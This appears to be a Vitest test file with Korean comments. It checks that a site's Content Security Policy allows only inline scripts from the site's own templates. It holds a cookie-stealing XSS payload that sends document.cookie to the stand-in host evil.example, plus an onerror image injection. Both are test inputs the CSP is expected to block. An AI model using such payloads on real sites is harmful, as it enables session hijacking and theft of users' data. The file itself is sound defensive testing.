// @vitest-environment node
// 공개 페이지 CSP — 실행을 허용하는 인라인 스크립트는 레포의 틀·운영 조각에서 온 것뿐이어야 한다.
import { describe, expect, it } from 'vitest';
import type { Post } from '@prisma/client';
import { inlineScriptHashes } from '@/lib/site-html';
import { columnPosts } from '@/data/columnPosts';
import { notices } from '@/data/notices';
import { articleNotFoundHtml, columnListHtml, dbArticleHtml, staticArticleHtml } from './column-pages';
import { notFoundHtml, privacyPolicyHtml, termsHtml } from './doc-pages';
import { noticeListHtml, noticePostHtml } from './notice-pages';
import { SITE_PAGES } from './registry';
import { htmlResponse, shellHtml, sitePageHtml, trustedScriptHashes } from './render';

const csp = (html: string) => htmlResponse(html).headers.get('content-security-policy') ?? '';
const INJECTED = '<script>fetch("https://evil.example/?c="+document.cookie)</script>';
const injectedHash = inlineScriptHashes(INJECTED)[0];

const listItems = columnPosts.slice(0, 3).map((p) => ({
  slug: p.slug,
  title: p.title,
  excerpt: p.excerpt,
  category: p.category,
  publishedAt: p.publishedAt,
  readMinutes: 5,
  cover: null,
  source: 'static' as const,
}));

describe('CSP: 허용 해시는 레포의 틀·운영 조각에서만 온다', () => {
  const outputs: [string, string][] = [
    ...SITE_PAGES.map((p): [string, string] => [p.path, sitePageHtml(p.path)]),
    ['/column', columnListHtml(listItems)],
    ...columnPosts.map((p): [string, string] => [`/column/${p.slug}`, staticArticleHtml(p)]),
    ['/notice', noticeListHtml()],
    ...notices.map((n): [string, string] => [`/notice/${n.no}`, noticePostHtml(n)]),
    ['/privacy-policy', privacyPolicyHtml()],
    ['/terms', termsHtml()],
    ['404', notFoundHtml()],
    ['칼럼 404', articleNotFoundHtml()],
  ];

  it('실제 페이지의 인라인 스크립트는 모두 허용 목록에 있다(정상 기능이 막히지 않는다)', () => {
    const trusted = trustedScriptHashes();
    for (const [name, html] of outputs) {
      const hashes = inlineScriptHashes(html);
      expect(hashes.length, name).toBeGreaterThan(0);
      for (const h of hashes) {
        expect(trusted.has(h), `${name}: 허용 목록에 없는 인라인 스크립트 ${h}`).toBe(true);
        expect(csp(html), name).toContain(h);
      }
    }
  });

  it('본문에 끼어든 스크립트는 허용하지 않는다', () => {
    const html = shellHtml({
      main: `<article><p>본문</p>${INJECTED}</article>`,
      mainClass: 'ws-doc',
      path: '/column/x',
      title: 't',
      description: 'd',
      jsonLd: [],
    });
    expect(html).toContain(INJECTED); // 걸러지지 않고 들어갔더라도
    const policy = csp(html);
    expect(policy).not.toContain(injectedHash); // 실행은 막힌다
    expect(policy).not.toContain('unsafe-inline');
    expect(policy).toMatch(/script-src 'self' 'inline-speculation-rules' 'sha256-/);
  });

  it('관리자 글 본문에 스크립트를 넣어도 허용 목록에 들어가지 않는다', () => {
    const now = new Date('2026-12-21T00:00:00Z');
    const post = {
      id: 'x',
      slug: 'x',
      title: '제목',
      content: `<p>본문</p>${INJECTED}<img src=x onerror="alert(1)">`,
      excerpt: null,
      category: '제작·리뉴얼',
      thumbnail: null,
      status: 'PUBLISHED',
      publishedAt: now,
      createdAt: now,
      updatedAt: now,
    } as unknown as Post;
    const policy = csp(dbArticleHtml(post));
    expect(policy).not.toContain(injectedHash);
    expect(policy).not.toContain('unsafe-inline');
  });
});
